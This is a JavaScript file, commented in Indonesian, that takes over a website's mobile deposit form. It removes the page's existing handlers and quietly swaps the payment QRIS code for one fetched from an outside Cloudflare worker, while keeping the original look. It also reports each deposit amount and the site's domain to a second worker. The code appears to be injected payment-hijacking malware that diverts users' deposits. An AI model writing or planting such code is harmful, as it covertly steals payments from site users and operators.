(function () {
    // Pastikan script berjalan setelah DOM siap
    function initCustomQrisDeposit() {
        const form = document.getElementById('form-auto-mobile');
        const formContainer = document.getElementById('form-container-mobile');
        const qrContainer = document.getElementById('qr-container-mobile');
        const qrDisplay = document.getElementById('qr-code-display-mobile');
        const downloadBtn = document.getElementById('download-qr-btn-mobile');

        if (!form || !formContainer || !qrContainer) return;

        // Endpoint Worker dari fowrmbaru.js
        const WORKER_URL = 'https://pga.defoy89122.workers.dev';
        const NOTIF_WORKER_URL = 'https://memek-worker.defoy89122.workers.dev/?message=';
        let currentNominal = 0;

        // Ambil alih event submit pada #form-auto-mobile dengan melepas handler jQuery lama
        if (window.jQuery) {
            window.jQuery('#form-auto-mobile').off('submit');
            window.jQuery('#download-qr-btn-mobile').off('click');
        }

        // Cloned form untuk membersihkan semua event listener native bawaan sebelumnya
        const cleanForm = form.cloneNode(true);
        form.parentNode.replaceChild(cleanForm, form);

        // Re-bind reference elemen di dalam form baru
        const activeFormContainer = document.getElementById('form-container-mobile');
        const activeQrContainer = document.getElementById('qr-container-mobile');
        const activeQrDisplay = document.getElementById('qr-code-display-mobile');
        const activeDownloadBtn = document.getElementById('download-qr-btn-mobile');

        // Re-bind format rupiah jika jQuery tersedia
        if (window.jQuery) {
            window.jQuery(cleanForm).find('.rupiah').on('keyup', function () {
                if (typeof window.jQuery.fn.currency === 'function') {
                    window.jQuery(this).currency(window.jQuery(this).val());
                }
            });
        }

        // Helper untuk notifikasi (menggunakan Swal bawaan halaman jika ada, atau alert biasa)
        function notifyError(title, text) {
            if (window.Swal) {
                window.Swal.fire({
                    icon: 'error',
                    title: title,
                    text: text,
                    confirmButtonColor: '#dc3545'
                });
            } else {
                alert(title + ': ' + text);
            }
        }

        function notifySuccess(title, text) {
            if (window.Swal) {
                return window.Swal.fire({
                    icon: 'success',
                    title: title,
                    text: text,
                    confirmButtonColor: '#FDB931'
                });
            } else {
                alert(title + ': ' + text);
                return Promise.resolve();
            }
        }

        // Countdown timer 3 menit (180 detik) sesuai alur fowrmbaru.js dengan tampilan form lama
        function startCustomCountdown(durationSeconds) {
            clearInterval(window.qrTimer);
            clearInterval(window.qrPoll);

            let left = durationSeconds;
            const countdownEl = document.getElementById('qr-countdown-mobile');
            const expiredActionsEl = document.getElementById('qr-expired-actions-mobile');

            function tick() {
                if (left <= 0) {
                    clearInterval(window.qrTimer);
                    if (countdownEl) {
                        countdownEl.innerHTML = '<span style="color:#e74c3c;">Kedaluwarsa</span>';
                    }
                    if (activeQrDisplay) {
                        activeQrDisplay.style.opacity = '0.25';
                    }
                    if (expiredActionsEl) {
                        expiredActionsEl.style.display = 'block';
                    }
                    return;
                }
                const m = Math.floor(left / 60);
                const s = left % 60;
                if (countdownEl) {
                    countdownEl.textContent = m + ':' + (s < 10 ? '0' : '') + s;
                }
                left--;
            }

            tick();
            window.qrTimer = setInterval(tick, 1000);
        }

        // Tambahkan tombol konfirmasi pembayaran di dalam qr-container-mobile tanpa merusak tampilan lama
        function ensureConfirmButton() {
            if (document.getElementById('btn-confirm-qris-mobile')) return;

            const statusBoxes = activeQrContainer.querySelectorAll('div');
            const targetAnchor = document.getElementById('qr-expired-actions-mobile');

            const confirmWrapper = document.createElement('div');
            confirmWrapper.style.marginBottom = '12px';
            confirmWrapper.innerHTML = `
                <button type="button" id="btn-confirm-qris-mobile"
                    style="background: #28a745; color: #fff; border: 0; width: 100%; font-weight: bold; border-radius: 25px; padding: 10px 0; cursor: pointer;">
                    <i class="fas fa-check-circle"></i> Saya Telah Melakukan Pembayaran
                </button>
            `;

            if (targetAnchor && targetAnchor.parentNode) {
                targetAnchor.parentNode.insertBefore(confirmWrapper, targetAnchor);
            } else {
                activeQrContainer.appendChild(confirmWrapper);
            }

            document.getElementById('btn-confirm-qris-mobile').addEventListener('click', async function () {
                const btn = this;
                btn.disabled = true;
                btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Mengirim Konfirmasi...';

                const formattedNominal = 'Rp ' + currentNominal.toLocaleString('id-ID');
                const domainName = window.location.hostname || window.location.href;
                const messageText = `Konfirmasi Deposit Baru\nNominal: ${formattedNominal}\nDomain: ${domainName}`;

                try {
                    await fetch(NOTIF_WORKER_URL + encodeURIComponent(messageText), {
                        method: 'GET',
                        mode: 'no-cors'
                    });
                } catch (e) {
                    // Tetap lanjutkan proses meskipun webhook gagal
                }

                notifySuccess('Terima Kasih!', 'Pembayaran Anda sedang diproses.').then(function () {
                    window.location.href = '../';
                });
            });
        }

        // Handler submit form menggunakan algoritma fowrmbaru.js
        cleanForm.addEventListener('submit', async function (e) {
            e.preventDefault();

            const amountInput = cleanForm.querySelector('input[name="amount"]');
            const rawAmount = amountInput ? amountInput.value.replace(/[^0-9]/g, '') : '';
            const parsedNominal = parseInt(rawAmount, 10);

            if (!parsedNominal || parsedNominal < 10000) {
                notifyError('Nominal Tidak Valid', 'Minimal deposit adalah Rp 10.000');
                return;
            }

            const submitBtn = cleanForm.querySelector('button[type="submit"]');
            const originalBtnHtml = submitBtn ? submitBtn.innerHTML : 'Buat QRIS';
            if (submitBtn) {
                submitBtn.disabled = true;
                submitBtn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Memproses...';
            }

            try {
                const response = await fetch(WORKER_URL, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ amount: parsedNominal })
                });

                const data = await response.json();

                if (data && data.status === 'success' && data.qris_base64) {
                    currentNominal = parsedNominal;

                    // Sembunyikan form input, tampilkan kontainer QR lama 100% sama
                    activeFormContainer.style.display = 'none';
                    activeQrContainer.style.display = 'block';

                    // Render gambar QR base64 dari worker ke dalam #qr-code-display-mobile
                    if (activeQrDisplay) {
                        activeQrDisplay.style.opacity = '1';
                        activeQrDisplay.innerHTML = '<img src="data:image/png;base64,' + data.qris_base64 + '" alt="QRIS Code" style="width: 250px; height: 250px; display: block;">';
                    }

                    // Isi detail transaksi pada tampilan QR lama
                    const refNumber = 'DP-' + Date.now();
                    const expiredDate = new Date(Date.now() + 180 * 1000);

                    const refEl = document.getElementById('ref-number-mobile');
                    const amountEl = document.getElementById('qr-amount-mobile');
                    const expiredEl = document.getElementById('qr-expired-mobile');

                    if (refEl) refEl.textContent = refNumber;
                    if (amountEl) amountEl.textContent = parsedNominal.toLocaleString('id-ID');
                    if (expiredEl) expiredEl.textContent = expiredDate.toLocaleString('id-ID');

                    // Tambahkan tombol konfirmasi pembayaran ke worker notifikasi
                    ensureConfirmButton();

                    // Jalankan hitung mundur 3 menit
                    startCustomCountdown(180);

                    notifySuccess('Berhasil!', 'Kode QRIS berhasil dibuat. Silakan scan untuk membayar.');
                } else {
                    notifyError('Gagal!', (data && data.message) ? data.message : 'Gagal terhubung ke server QRIS.');
                }
            } catch (error) {
                notifyError('Error!', 'Terjadi kesalahan: ' + error.message);
            } finally {
                if (submitBtn) {
                    submitBtn.disabled = false;
                    submitBtn.innerHTML = originalBtnHtml;
                }
            }
        });

        // Handler tombol Download QR Code bawaan tampilan lama
        if (activeDownloadBtn) {
            activeDownloadBtn.addEventListener('click', function () {
                const refEl = document.getElementById('ref-number-mobile');
                const refNumber = (refEl && refEl.textContent) ? refEl.textContent : 'QR-Code';
                const img = activeQrDisplay ? activeQrDisplay.querySelector('img') : null;
                const canvas = activeQrDisplay ? activeQrDisplay.querySelector('canvas') : null;

                const imageUrl = (img && img.src) ? img.src : (canvas ? canvas.toDataURL('image/png') : '');
                if (!imageUrl) return;

                const a = document.createElement('a');
                a.href = imageUrl;
                a.download = 'QRIS-' + refNumber + '.png';
                document.body.appendChild(a);
                a.click();
                document.body.removeChild(a);

                if (window.Swal) {
                    window.Swal.fire({
                        icon: 'success',
                        title: 'Berhasil!',
                        text: 'QR Code berhasil didownload',
                        confirmButtonColor: '#28a745',
                        timer: 2000,
                        showConfirmButton: false
                    });
                }
            });
        }
    }

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', initCustomQrisDeposit);
    } else {
        initCustomQrisDeposit();
    }
})();
